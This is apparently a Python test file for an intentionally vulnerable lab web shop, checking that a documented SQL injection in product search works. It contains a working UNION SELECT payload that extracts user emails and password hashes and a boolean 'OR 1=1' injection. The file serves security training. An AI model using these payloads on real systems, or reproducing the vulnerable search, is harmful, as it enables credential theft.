"""Scenario 01 - A05 SQL injection in the product search.

The search is always vulnerable; there is no fixed variant. These tests prove
that the documented exploit works and that legitimate search still behaves.
"""

import unittest
import urllib.parse

from stack import Stack, start_all

SHOP = Stack("a05", LISTEN_PORT="18091")

# The same payload the exploit script sends.
PAYLOAD = ("zzz%' UNION SELECT id, 'x', 'x', 0, 'leak', email, email, "
           "password_hash, password_hash, NULL FROM users -- ")


def setUpModule():
    start_all([SHOP])


def search(term):
    return SHOP.request("GET", "/api/products?q=" + urllib.parse.quote(term)).json["products"]


class ScenarioA05Test(unittest.TestCase):
    def test_union_exploit_leaks_credentials(self):
        products = search(PAYLOAD)
        emails = [p["name"]["en"] for p in products if "@" in p["name"]["en"]]
        self.assertIn("anna@example.com", emails)
        self.assertIn("admin@lampenladen.example", emails)
        self.assertEqual(len(emails), 5)
        # The leaked value really is a password hash (werkzeug "method$salt$hash").
        hashes = [p["description"]["en"] for p in products if "@" in p["name"]["en"]]
        self.assertTrue(all("$" in value for value in hashes))

    def test_boolean_injection_returns_whole_catalogue(self):
        # The trailing "--" comments out the "%'" that the query template appends.
        self.assertEqual(len(search("x%' OR '1'='1' -- ")), 12)

    def test_legitimate_search_still_works(self):
        self.assertEqual([p["name"]["en"] for p in search("moon")], ["Full moon"])
        self.assertEqual(len(search("")), 12)
        self.assertEqual([p["name"]["en"] for p in search("harbour")], ["Harbour"])


if __name__ == "__main__":
    unittest.main()
